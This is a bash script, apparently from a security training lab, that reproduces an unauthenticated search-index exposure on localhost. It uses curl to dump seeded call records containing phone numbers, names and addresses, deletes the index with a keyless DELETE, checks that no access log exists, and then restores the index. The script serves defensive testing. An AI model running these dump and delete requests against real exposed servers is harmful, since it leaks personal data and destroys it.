#!/usr/bin/env bash
# main（脆弱性のある構成）で、検証用の検索インデックスが外部から読み出し・削除できることを再現する。
# 期待どおりに再現できなければ終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23580}"
INDEX_PORT="${LAB_INDEX_PORT:-23581}"
BASE_URL="http://127.0.0.1:${PORT}"
INDEX_URL="http://127.0.0.1:${INDEX_PORT}"
ANALYST="Authorization: Bearer tok_analyst_demo"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  # ready ではこのラボの識別子だけを確かめる（solution に当てたとき、攻撃の段で落ちることを示すため）
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-callqa-lab" and d.get("index_ready") is True and d.get("records_seeded")==6 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "jusnity-callqa-lab did not become ready on ${BASE_URL}"

echo "=== [1] Layer 1+2: the index server answers from outside the app, without any key ==="
health="$(curl -sS -m 3 "${INDEX_URL}/health" 2>/dev/null || true)"
printf '%s' "$health" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="lab-demo-indexd" else 1)' 2>/dev/null \
  || fail "expected lab-demo-indexd to answer directly on ${INDEX_URL} (got: ${health:0:120})"

code="$(curl -sS -o "$TMP_DIR/cat.json" -w '%{http_code}' -m 3 "${INDEX_URL}/_cat/indexes" 2>/dev/null || true)"
[[ "$code" == "200" ]] || fail "expected keyless GET /_cat/indexes to return 200, got ${code}"
code="$(curl -sS -o "$TMP_DIR/dump.json" -w '%{http_code}' -m 3 "${INDEX_URL}/indexes/calls/_dump" 2>/dev/null || true)"
[[ "$code" == "200" ]] || fail "expected keyless GET /indexes/calls/_dump to return 200, got ${code}"

echo "=== [2] Layer 3: the dumped index holds raw phone numbers and spoken names / addresses ==="
python3 - "$TMP_DIR/cat.json" "$TMP_DIR/dump.json" <<'PY'
import json, pathlib, sys
cat = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
dump = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
names = {x.get("name"): x.get("docs") for x in cat.get("indexes", [])}
if names.get("calls") != 6:
    sys.exit(f"FAIL: expected index 'calls' with 6 docs in /_cat/indexes, got {names}")
docs = dump.get("documents") or []
if len(docs) != 6:
    sys.exit(f"FAIL: expected 6 dumped documents, got {len(docs)}")
text = json.dumps(docs, ensure_ascii=False)
for marker in ("090-0000-0011", "090-0000-0015", "山田 太郎", "佐藤 花子", "東京都サンプル区一丁目1-1", "090-0000-0099"):
    if marker not in text:
        sys.exit(f"FAIL: expected raw marker {marker!r} in the dumped index")
if not all("caller_number" in d for d in docs):
    sys.exit("FAIL: expected every dumped document to carry caller_number")
print("REPRODUCED: keyless dump returned 6 documents with raw caller numbers and spoken names / addresses.")
PY

echo "=== [3] Layer 1+2: a keyless DELETE from outside removes the index, and the console stops working ==="
code="$(curl -sS -o "$TMP_DIR/del.json" -w '%{http_code}' -m 3 -X DELETE "${INDEX_URL}/indexes/calls" 2>/dev/null || true)"
[[ "$code" == "200" ]] || fail "expected keyless DELETE /indexes/calls to return 200, got ${code}"
code="$(curl -sS -o "$TMP_DIR/after.json" -w '%{http_code}' -m 5 -H "$ANALYST" "${BASE_URL}/api/search?q=%E4%BF%9D%E7%95%99" 2>/dev/null || true)"
[[ "$code" == "503" ]] || fail "expected console search to return 503 after the index was deleted, got ${code}"
python3 - "$TMP_DIR/after.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d != {"detail": "index_unavailable"}:
    sys.exit(f"FAIL: unexpected body after deletion: {d}")
print("REPRODUCED: index 'calls' was deleted by a keyless request; console search now returns 503 index_unavailable.")
PY

echo "=== [4] Layer 4: nothing records who dumped or deleted the index ==="
logs="$(docker compose exec -T indexd sh -c 'find /data -type f ! -path "/data/indexes/*" | wc -l')" \
  || fail "docker compose exec indexd failed"
logs="${logs//[[:space:]]/}"
[[ "$logs" == "0" ]] || fail "expected no access-log files under /data on vulnerable main, found ${logs}"
echo "REPRODUCED: no access log exists under /data (INDEXD_ACCESS_LOG is unset)."

echo "=== [5] Restore the index for the next exercise ==="
docker compose exec -T api python3 reindex.py >/dev/null || fail "reindex failed"
code="$(curl -sS -o "$TMP_DIR/restored.json" -w '%{http_code}' -m 5 -H "$ANALYST" "${BASE_URL}/api/search?q=%E4%BF%9D%E7%95%99" 2>/dev/null || true)"
[[ "$code" == "200" ]] || fail "expected console search to work again after reindex, got ${code}"
python3 - "$TMP_DIR/restored.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d.get("total") != 3:
    sys.exit(f"FAIL: expected 3 hits for the quality keyword after reindex, got {d.get('total')}")
print("Index restored (3 hits for the quality keyword).")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
